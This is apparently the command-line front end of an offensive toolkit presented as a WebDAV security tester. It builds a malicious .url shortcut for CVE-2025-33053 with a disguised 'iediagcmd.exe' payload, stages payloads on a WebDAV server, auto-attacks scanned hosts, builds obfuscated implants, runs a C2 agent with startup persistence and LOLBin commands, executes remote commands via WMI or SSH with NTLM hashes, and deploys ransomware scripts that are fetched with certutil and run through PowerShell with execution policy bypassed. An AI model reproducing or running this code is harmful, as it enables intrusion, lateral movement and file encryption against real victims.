import argparse
import json
import logging
import os
import sys
import textwrap
import time
from shutil import copyfile
import platform
from LureCraft.snare.snare import Snare
from LureCraft.lateral_movement.scanner import NetworkScanner
from LureCraft.lateral_movement.artifact_finder import ArtifactFinder
from LureCraft.persistence import add_to_startup
from agent import start_agent
from c2_controller import C2Controller
from ssh_exec import SshExec
from wmi_exec import WmiExec

# Assuming other modules are in the same directory or PYTHONPATH
from webdav_security_tester import WebDAVSecurityTester
from webdav_server import DAVServer
from url_payload_generator import URLPayloadGenerator
from nmap_scanner import NmapScanner
from cve_lookup import CVELookup
from payload_mapper import PayloadMapper

# Setup basic logging for the CLI tool itself.
logging.basicConfig(level=logging.INFO, format='%(asctime)s - [%(levelname)s] %(name)s (CLI): %(message)s')
logger = logging.getLogger(__name__)

def generate_attack_package(p_path, d_path, c2_url):
    """
    Generates a complete attack package including a malicious .url file
    and copies the necessary payload and decoy files to the WebDAV root.
    """
    logger.info("Generating attack package...")
    webdav_reports_path = os.path.join("webdav_root", "reports")
    os.makedirs(webdav_reports_path, exist_ok=True)

    # Use the new URLPayloadGenerator to create the .url file
    url_generator = URLPayloadGenerator(config={'output_dir': '.'})
    url_file_path = url_generator.generate(
        'cve_2025_33053',
        params={'c2_url': c2_url, 'decoy_path': d_path}
    )

    try:
        # Copy and rename payload
        payload_dest = os.path.join(webdav_reports_path, "iediagcmd.exe")
        copyfile(p_path, payload_dest)

        # Copy decoy document
        decoy_filename = os.path.basename(d_path)
        decoy_dest = os.path.join(webdav_reports_path, decoy_filename)
        copyfile(d_path, decoy_dest)

        print("\n[+] Package generated successfully.")
        print(f"    - Payload and decoy copied to: {webdav_reports_path}")
        print(f"    - Shortcut created at: {os.path.abspath(url_file_path)}")
        print("\n[!] Run 'python ewt_cli.py serve --tls' to host the files.")

        # Instruct on how to observe C2 callback
        print("\n[*] To observe the C2 callback, start the WebDAV server and have the victim open the generated '.url' file.")
        print("[*] The server will log the request for the payload.")

    except FileNotFoundError as e:
        logger.error(f"File not found during package generation: {e}. Please check your paths.")
    except Exception as e:
        logger.critical(f"An unexpected error occurred during package generation: {e}", exc_info=True)


def auto_attack(args):
    """
    Orchestrates the auto-attack process.
    """
    logger.info(f"Starting auto-attack on target: {args.target}")

    # 1. Scan the target
    scanner = NmapScanner()
    scan_results = scanner.scan(args.target)
    if not scan_results:
        logger.error("Nmap scan failed. Aborting auto-attack.")
        return

    # 2. Look up CVEs
    cve_lookup = CVELookup()
    all_cves = []
    if 'scan' in scan_results:
        for host in scan_results['scan']:
            if 'tcp' in scan_results['scan'][host]:
                for port in scan_results['scan'][host]['tcp']:
                    service = scan_results['scan'][host]['tcp'][port]
                    keyword = f"{service['product']} {service['version']}"
                    logger.info(f"Searching for CVEs related to: {keyword}")
                    cves = cve_lookup.search(keyword)
                    if cves and 'vulnerabilities' in cves:
                        all_cves.extend(cves['vulnerabilities'])

    if not all_cves:
        logger.warning("No CVEs found for the discovered services.")
        return

    # 3. Map CVEs to payloads and run tests
    mapper = PayloadMapper()
    config = {
        'webdav_url': args.url,
        'username': args.username,
        'password': args.password,
        'output_dir': args.output_dir,
        'report_dir': args.report_dir or os.path.join(args.output_dir, 'reports'),
        'timeout': args.timeout,
        'verify_ssl': args.verify_ssl,
        'log_level': getattr(logging, args.log_level.upper())
    }
    tester = WebDAVSecurityTester(config)

    for cve in all_cves:
        cve_id = cve['cve']['id']
        logger.info(f"Attempting to run test for CVE: {cve_id}")
        # Assuming a direct mapping from CVE ID to a test payload name.
        # The WebDAVSecurityTester's run_test for 'cve' type handles the logic.
        tester.run_test('cve', cve_id)

    report_file_path = tester.generate_report()
    if report_file_path:
        logger.info(f"Auto-attack finished. Report generated at: {report_file_path}")
    else:
        logger.warning("Auto-attack finished, but report generation failed or no results to report.")


def run_snare_checks(args):
    """
    Executes the Snare post-exploitation module.
    """
    logger.info("Running Snare post-exploitation checks for Windows local privilege escalation...")
    # In a real scenario, dev_mode would be False. This allows testing on non-Windows.
    is_dev = platform.system() != "Windows" or args.dev_mode
    snare = Snare(dev_mode=is_dev)
    snare.run_checks()
    print("\n--- Snare Module Results ---")
    print(snare.to_json())
    print("--------------------------\n")

def run_lateral_movement_scan(args):
    """
    Executes the lateral movement network scan.
    """
    logger.info(f"Starting network scan for lateral movement targets on subnet: {args.subnet}")
    scanner = NetworkScanner()
    results = scanner.scan_subnet(args.subnet)
    print("\n--- Lateral Movement Network Scan Results ---")
    print(json.dumps(results, indent=4))
    print("-------------------------------------------\n")

def run_artifact_finder(args):
    """
    Executes the lateral movement artifact finder.
    """
    logger.info("Searching for artifacts that could facilitate lateral movement...")
    finder = ArtifactFinder()
    finder.find_all()
    print("\n--- Lateral Movement Artifact Finder Results ---")
    print(finder.to_json())
    print("----------------------------------------------\n")

def main():
    """Main entry point for the Enhanced WebDAV Security Testing tool CLI."""
    parser = argparse.ArgumentParser(
        description='Enhanced WebDAV Security Assessment Tool - Test for vulnerabilities, build payloads, and host files.',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent('''
        Examples:
          # Run a single XSS test
          %(prog)s test --url https://webdav.example.com --test svg/script_tag --js-code "alert('XSS');"

          # Run a batch of tests from a config file
          %(prog)s batch --url https://webdav.example.com --config /path/to/my_tests.json

          # Build a payload from a template
          %(prog)s build --template ./templates/implant_v1.c.tpl --out ./payloads/implant.c --var1 "10.0.0.5" --var2 "4444"
          
          # Serve files from a directory over HTTPS
          %(prog)s serve --dir ./webdav_root --port 443 --tls
        ''')
    )
    subparsers = parser.add_subparsers(dest="command", help="Available commands")
    subparsers.required = True

    # --- Serve Command ---
    serve_parser = subparsers.add_parser("serve", help="Start a lightweight WebDAV server for payload staging.")
    serve_parser.add_argument("--dir", default="./webdav_root", help="Root directory to serve files from. Default: ./webdav_root")
    serve_parser.add_argument("--host", default="0.0.0.0", help="Host IP to bind the server to. Default: 0.0.0.0")
    serve_parser.add_argument("--port", type=int, default=8080, help="Port to run the server on. Default: 8080")
    serve_parser.add_argument("--tls", action="store_true", help="Enable TLS/SSL for the server (requires cert.pem and key.pem).")

    # --- Test Command ---
    test_parser = subparsers.add_parser("test", help="Run single or list available security tests.")
    server_group = test_parser.add_argument_group('Server Connection')
    server_group.add_argument('--url', required=True, help='Target WebDAV server URL.')
    server_group.add_argument('--username', help='Username for WebDAV authentication.')
    server_group.add_argument('--password', help='Password for WebDAV authentication.')
    server_group.add_argument('--timeout', type=int, default=30, help='Request timeout in seconds.')
    server_group.add_argument('--no-verify-ssl', action='store_false', dest='verify_ssl', default=True, help='Disable SSL certificate verification.')
    execution_group = test_parser.add_mutually_exclusive_group(required=True)
    execution_group.add_argument('--test', metavar='TYPE/NAME', help='Run a single test (e.g., svg/script_tag or cve/CVE-2017-7269).')
    execution_group.add_argument('--list-tests', action='store_true', help='List all available test types.')
    payload_params_group = test_parser.add_argument_group('Payload Parameters (for --test mode)')
    payload_params_group.add_argument('--js-code', help="JavaScript code for SVG payloads.")
    payload_params_group.add_argument('--callback-url', help="Callback URL for exfiltration payloads.")
    output_group = test_parser.add_argument_group('Output and Reporting')
    output_group.add_argument('--output-dir', default='./ewt_output', help="Main directory for tool output.")
    output_group.add_argument('--report-dir', help="Specific directory for Markdown reports.")
    output_group.add_argument('--log-level', default='INFO', choices=['DEBUG', 'INFO', 'WARNING', 'ERROR', 'CRITICAL'], help='Set console logging level.')

    # --- Batch Command ---
    batch_parser = subparsers.add_parser("batch", help="Run a batch of tests from a JSON file.")
    batch_parser.add_argument('--config', required=True, metavar='JSON_FILE', help='Path to the JSON batch configuration file.')
    batch_server_group = batch_parser.add_argument_group('Server Connection')
    batch_server_group.add_argument('--url', required=True, help='Target WebDAV server URL.')
    batch_server_group.add_argument('--username', help='Username for WebDAV authentication.')
    batch_server_group.add_argument('--password', help='Password for WebDAV authentication.')
    batch_server_group.add_argument('--timeout', type=int, default=30, help='Request timeout.')
    batch_server_group.add_argument('--no-verify-ssl', action='store_false', dest='verify_ssl', default=True, help='Disable SSL certificate verification.')
    batch_output_group = batch_parser.add_argument_group('Output and Reporting')
    batch_output_group.add_argument('--output-dir', default='./ewt_output', help="Main directory for tool output.")
    batch_output_group.add_argument('--report-dir', help="Specific directory for Markdown reports.")
    batch_output_group.add_argument('--log-level', default='INFO', choices=['DEBUG', 'INFO', 'WARNING', 'ERROR', 'CRITICAL'], help='Set logging level.')

    # --- Build Command ---
    build_parser = subparsers.add_parser("build", help="Build payload source code from a template.")
    build_parser.add_argument('--template', required=True, help='Path to the payload template file.')
    build_parser.add_argument('--out', required=True, help='Output file for the generated payload source code.')
    build_parser.add_argument('--var1', required=True, help='Value for placeholder ##V1## (e.g., C2 IP).')
    build_parser.add_argument('--var2', required=True, help='Value for placeholder ##V2## (e.g., C2 Port).')
    build_parser.add_argument('--polymorphic', action='store_true', help='Enable polymorphic obfuscation for C/C++ templates.')

    # --- Snare Command ---
    snare_parser = subparsers.add_parser("snare", help="Run post-exploitation checks for local privilege escalation.")
    snare_parser.add_argument("--dev-mode", action="store_true", help="Force mock data for testing, even on Windows.")

    # --- Lateral Movement Command ---
    lat_parser = subparsers.add_parser("lateral-movement", help="Tools for lateral movement.")
    lat_subparsers = lat_parser.add_subparsers(dest="lat_command", help="Lateral movement commands")
    lat_subparsers.required = True
    scan_parser = lat_subparsers.add_parser("scan-network", help="Scan the local network for targets.")
    scan_parser.add_argument("--subnet", required=True, help="The subnet to scan (e.g., 192.168.1.0/24).")
    find_parser = lat_subparsers.add_parser("find-artifacts", help="Find artifacts for lateral movement.")

    # --- Agent Command ---
    agent_parser = subparsers.add_parser("agent", help="Start the C2 agent.")
    agent_parser.add_argument("--host", default="0.0.0.0", help="Host to bind the agent to.")
    agent_parser.add_argument("--port", type=int, default=8888, help="Port to run the agent on.")
    agent_parser.add_argument("--token", default="your-secret-token", help="Authentication token for the C2.")
    agent_parser.add_argument("--tls", action="store_true", help="Enable TLS for the C2 server.")

    # --- Persist Command ---
    persist_parser = subparsers.add_parser("persist", help="Add the agent to startup for persistence.")
    persist_parser.add_argument("--script", required=True, help="The full path to the agent script (e.g., C:\\path\\to\\agent.py).")

    # --- Control Command ---
    control_parser = subparsers.add_parser("control", help="Control a running C2 agent.")
    control_subparsers = control_parser.add_subparsers(dest="control_command", help="Control commands")
    control_subparsers.required = True
    shutdown_parser = control_subparsers.add_parser("shutdown", help="Shutdown the C2 agent.")
    lolbin_parser = control_subparsers.add_parser("execute-lolbin", help="Execute a LOLBin command on the agent.")
    lolbin_parser.add_argument("--lolbin", required=True, help="The name of the LOLBin recipe to use (e.g., certutil_download).")
    lolbin_parser.add_argument("--params", required=True, help='JSON string of parameters for the LOLBin (e.g., \'{\"url\":\"http://example.com/file\",\"local_path\":\"C:\\\\temp\\\\file\"}\').')
    control_parser.add_argument("--target", required=True, help="The base URL of the agent (e.g., https://127.0.0.1:8888).")
    control_parser.add_argument("--token", required=True, help="The C2 authentication token.")

    # --- Auto-Attack Command ---
    auto_attack_parser = subparsers.add_parser("auto-attack", help="Automatically scan a target, find vulnerabilities, and generate payloads.")
    auto_attack_parser.add_argument('--target', required=True, help='The target IP address or hostname to scan.')
    auto_attack_parser.add_argument('--url', required=True, help='Target WebDAV server URL.')
    auto_attack_parser.add_argument('--username', help='Username for WebDAV authentication.')
    auto_attack_parser.add_argument('--password', help='Password for WebDAV authentication.')
    auto_attack_parser.add_argument('--timeout', type=int, default=30, help='Request timeout in seconds.')
    auto_attack_parser.add_argument('--no-verify-ssl', action='store_false', dest='verify_ssl', default=True, help='Disable SSL certificate verification.')
    auto_attack_parser.add_argument('--output-dir', default='./ewt_output', help="Main directory for tool output.")
    auto_attack_parser.add_argument('--report-dir', help="Specific directory for Markdown reports.")
    auto_attack_parser.add_argument('--log-level', default='INFO', choices=['DEBUG', 'INFO', 'WARNING', 'ERROR', 'CRITICAL'], help='Set console logging level.')

    # --- Remote Command ---
    remote_parser = subparsers.add_parser("remote", help="Execute commands on remote systems.")
    remote_subparsers = remote_parser.add_subparsers(dest="remote_command", help="Remote commands")
    remote_subparsers.required = True
    exec_parser = remote_subparsers.add_parser("exec", help="Execute a command on a target.")
    exec_parser.add_argument("--target", required=True, help="The target IP address or hostname.")
    exec_parser.add_argument("--os", required=True, choices=['windows', 'linux'], help="The operating system of the target.")
    exec_parser.add_argument("--user", required=True, help="The username for authentication.")
    exec_parser.add_argument("--password", help="The password for authentication.")
    exec_parser.add_argument("--key-file", help="The path to an SSH private key file (for Linux).")
    exec_parser.add_argument("--hashes", help="NTLM hashes for authentication (for Windows).")
    exec_parser.add_argument("command", help="The command to execute.")

    deploy_parser = remote_subparsers.add_parser("deploy-netreset", help="Deploy and execute the network reset script on a Linux target.")
    deploy_parser.add_argument("--target", required=True, help="The target IP address or hostname.")
    deploy_parser.add_argument("--user", required=True, help="The username for authentication.")
    deploy_parser.add_argument("--password", help="The password for authentication.")
    deploy_parser.add_argument("--key-file", help="The path to an SSH private key file.")
    deploy_parser.add_argument("--apply", action="store_true", help="Run the script with --apply to make changes.")

    ransomware_parser = remote_subparsers.add_parser("deploy-ransomware", help="Deploy the ransomware simulation to an initial target.")
    ransomware_parser.add_argument("--target", required=True, help="The target IP address or hostname.")
    ransomware_parser.add_argument("--os", required=True, choices=['windows', 'linux'], help="The operating system of the target.")
    ransomware_parser.add_argument("--user", required=True, help="The username for authentication.")
    ransomware_parser.add_argument("--password", help="The password for authentication.")
    ransomware_parser.add_argument("--key-file", help="The path to an SSH private key file (for Linux).")
    ransomware_parser.add_argument("--start-path", required=True, help="The directory to start encrypting from on the target (e.g., C:\\Users or /home).")
    ransomware_parser.add_argument("--webdav-url", help="The URL of the WebDAV server hosting the ransomware scripts (required for Windows).")

    args = parser.parse_args()

    if hasattr(args, 'log_level'):
        logging.getLogger().setLevel(getattr(logging, args.log_level.upper()))

    # --- Command Handling ---

    if args.command == "snare":
        run_snare_checks(args)
        sys.exit(0)

    if args.command == "lateral-movement":
        if args.lat_command == "scan-network":
            run_lateral_movement_scan(args)
        elif args.lat_command == "find-artifacts":
            run_artifact_finder(args)
        sys.exit(0)

    if args.command == "agent":
        start_agent(host=args.host, port=args.port, token=args.token, use_tls=args.tls)
        sys.exit(0)

    if args.command == "persist":
        add_to_startup(args.script)
        sys.exit(0)

    if args.command == "control":
        controller = C2Controller(args.target, args.token)
        if args.control_command == "shutdown":
            result = controller.shutdown()
            print(json.dumps(result, indent=4))
        elif args.control_command == "execute-lolbin":
            try:
                params = json.loads(args.params)
                result = controller.execute_lolbin(args.lolbin, params)
                print(json.dumps(result, indent=4))
            except json.JSONDecodeError:
                logger.error("Invalid JSON format for --params argument.")
                sys.exit(1)
        sys.exit(0)

    if args.command == "serve":
        server = DAVServer(root_path=args.dir, host=args.host, port=args.port, use_tls=args.tls)
        server.start()
        sys.exit(0)

    if args.command == "build":
        try:
            with open(args.template, 'r') as f:
                tpl_data = f.read()
            
            p_code = tpl_data.replace('##V1##', args.var1).replace('##V2##', str(args.var2))

            if args.polymorphic:
                from polymorphic_engine import PolymorphicEngine
                engine = PolymorphicEngine(p_code)
                p_code = engine.obfuscate()
                print("[+] Polymorphic obfuscation applied.")

            with open(args.out, 'w') as f:
                f.write(p_code)
            print(f"[+] Payload source generated successfully: {args.out}")
        except FileNotFoundError:
            logger.error(f"Template file not found: {args.template}")
            sys.exit(1)
        except Exception as e:
            logger.critical(f"An error occurred during payload generation: {e}", exc_info=True)
            sys.exit(1)
        sys.exit(0)

    if args.command == "auto-attack":
        auto_attack(args)
        sys.exit(0)

    if args.command == "remote":
        if args.remote_command == "exec":
            if args.os == 'windows':
                try:
                    executor = WmiExec(args.target, args.user, args.password, hashes=args.hashes)
                    output = executor.execute(args.command)
                    print("--- Remote Command Output ---")
                    print(output)
                    print("-----------------------------")
                except Exception as e:
                    logger.error(f"Failed to execute command on Windows: {e}")
            elif args.os == 'linux':
                try:
                    with SshExec(args.target, args.user, args.password, key_filename=args.key_file) as executor:
                        stdout, stderr = executor.execute(args.command)
                        print("--- Remote Command STDOUT ---")
                        print(stdout)
                        print("--- Remote Command STDERR ---")
                        print(stderr)
                        print("-----------------------------")
                except Exception as e:
                    logger.error(f"Failed to execute command on Linux: {e}")
        elif args.remote_command == "deploy-netreset":
            try:
                with SshExec(args.target, args.user, args.password, key_filename=args.key_file) as executor:
                    remote_path = f"/tmp/netreset_{int(time.time())}.sh"
                    logger.info(f"Uploading netreset script to {args.target}:{remote_path}")
                    if not executor.upload_file("tools/netreset_dynamic.sh", remote_path):
                        raise Exception("File upload failed.")

                    logger.info("Setting execute permissions on remote script.")
                    stdout, stderr = executor.execute(f"chmod +x {remote_path}")
                    if stderr:
                        raise Exception(f"Failed to set permissions: {stderr}")

                    exec_command = f"sudo {remote_path}"
                    if args.apply:
                        exec_command += " --apply"

                    logger.info(f"Executing script on remote target: {exec_command}")
                    stdout, stderr = executor.execute(exec_command)
                    print("--- Netreset Script STDOUT ---")
                    print(stdout)
                    print("--- Netreset Script STDERR ---")
                    print(stderr)
                    print("-----------------------------")

                    logger.info("Cleaning up remote script.")
                    executor.execute(f"rm {remote_path}")

            except Exception as e:
                logger.error(f"Failed to deploy netreset script: {e}")
        elif args.remote_command == "deploy-ransomware":
            if args.os == 'linux':
                try:
                    with SshExec(args.target, args.user, args.password, key_filename=args.key_file) as executor:
                        scripts = {
                            "ransomware_simulator.py": f"/tmp/ransomware_simulator_{int(time.time())}.py",
                            "propagate_ransomware.py": f"/tmp/propagate_ransomware_{int(time.time())}.py",
                            "ransomware_screen.py": f"/tmp/ransomware_screen_{int(time.time())}.py",
                            "ransomware_screen.tcss": f"/tmp/ransomware_screen_{int(time.time())}.tcss"
                        }

                        logger.info(f"Uploading ransomware scripts to {args.target}")
                        for local_path, remote_path in scripts.items():
                            if not executor.upload_file(local_path, remote_path):
                                raise Exception(f"Upload of {local_path} failed.")

                        exec_command = f"python3 {scripts['propagate_ransomware.py']} --start-path {args.start_path} --initial-host {args.target}"
                        logger.info(f"Executing ransomware simulation on {args.target}: {exec_command}")
                        stdout, stderr = executor.execute(exec_command)
                        print("--- Ransomware Deployment STDOUT ---")
                        print(stdout)
                        print("--- Ransomware Deployment STDERR ---")
                        print(stderr)
                        print("----------------------------------")
                except Exception as e:
                    logger.error(f"Failed to deploy ransomware to Linux target: {e}")
            elif args.os == 'windows':
                if not args.webdav_url:
                    logger.error("--webdav-url is required for Windows deployment.")
                    sys.exit(1)
                try:
                    executor = WmiExec(args.target, args.user, args.password, hashes=args.hashes)

                    scripts = ["ransomware_simulator.py", "propagate_ransomware.py", "ransomware_screen.py", "ransomware_screen.tcss", "Invoke-Ransomware.ps1"]
                    remote_dir = "C:\\Windows\\Temp"

                    for script in scripts:
                        url = f"{args.webdav_url.rstrip('/')}/payloads/{script}"
                        remote_path = f"{remote_dir}\\{script}"
                        download_command = f"certutil.exe -urlcache -split -f {url} {remote_path}"

                        logger.info(f"Downloading {script} to {args.target}:{remote_path}")
                        output = executor.execute(download_command)
                        if "CertUtil: -URLCache command completed successfully" not in output:
                            raise Exception(f"Failed to download {script}. Output: {output}")

                    ps_args = f"--start-path {args.start_path} --initial-host {args.target} --webdav-url {args.webdav_url}"
                    exec_command = f"powershell.exe -ExecutionPolicy Bypass -File {remote_dir}\\Invoke-Ransomware.ps1 {ps_args}"
                    logger.info(f"Executing ransomware simulation on {args.target} via PowerShell wrapper.")
                    output = executor.execute(exec_command)
                    print("--- Ransomware Deployment Output ---")
                    print(output)
                    print("----------------------------------")

                except Exception as e:
                    logger.error(f"Failed to deploy ransomware to Windows target: {e}")

        sys.exit(0)

    # --- Logic for 'test' and 'batch' ---
    config = {
        'webdav_url': args.url,
        'username': args.username,
        'password': args.password,
        'output_dir': args.output_dir,
        'report_dir': args.report_dir or os.path.join(args.output_dir, 'reports'),
        'timeout': args.timeout,
        'verify_ssl': args.verify_ssl,
        'log_level': getattr(logging, args.log_level.upper())
    }

    try:
        tester = WebDAVSecurityTester(config)
    except Exception as e:
        logger.critical(f"Failed to initialize WebDAVSecurityTester: {e}", exc_info=True)
        sys.exit(1)

    if args.command == "test":
        if args.list_tests:
            logger.info("Listing available tests...")
            available_tests = tester.get_all_available_tests()
            if available_tests:
                print("\nAvailable tests (format: filetype/payloadname):")
                for test_name in available_tests:
                    print(f"  - {test_name}")
            else:
                print("No tests available or found.")
            sys.exit(0)
        
        if args.test:
            payload_params = {
                'js_code': args.js_code,
                'callback_url': args.callback_url
            }
            payload_params = {k: v for k, v in payload_params.items() if v is not None}
            
            try:
                file_type, payload_name = args.test.split('/', 1)
                logger.info(f"Running single test: FileType='{file_type}', PayloadName='{payload_name}', Params={payload_params}")
                tester.run_test(file_type, payload_name, params=payload_params)
            except ValueError:
                logger.error(f"Invalid format for --test argument: '{args.test}'. Must be 'filetype/payloadname'.")
                sys.exit(1)
            except Exception as e:
                logger.critical(f"An error occurred while running the test '{args.test}': {e}", exc_info=True)
                sys.exit(1)

    elif args.command == "batch":
        logger.info(f"Running batch tests from file: {args.config}")
        if not os.path.exists(args.config):
            logger.critical(f"Batch configuration file not found: {args.config}")
            sys.exit(1)
        try:
            with open(args.config, 'r', encoding='utf-8') as f:
                batch_data = json.load(f)
            
            test_configs = batch_data.get('tests', [])
            if not isinstance(test_configs, list):
                 raise TypeError("The 'tests' key in the batch file must contain a list of test configurations.")

            tester.run_batch_tests(test_configs)
        except (json.JSONDecodeError, TypeError) as ex:
            logger.critical(f"Invalid format in batch file {args.config}: {ex}")
            sys.exit(1)
        except Exception as e:
            logger.critical(f"An error occurred during batch test execution: {e}", exc_info=True)
            sys.exit(1)

    logger.info("Attempting to generate final report...")
    report_file_path = tester.generate_report()
    if report_file_path:
        logger.info(f"Execution finished. Report generated at: {report_file_path}")
    else:
        logger.warning("Execution finished, but report generation failed or no results to report.")

if __name__ == "__main__":
    main()
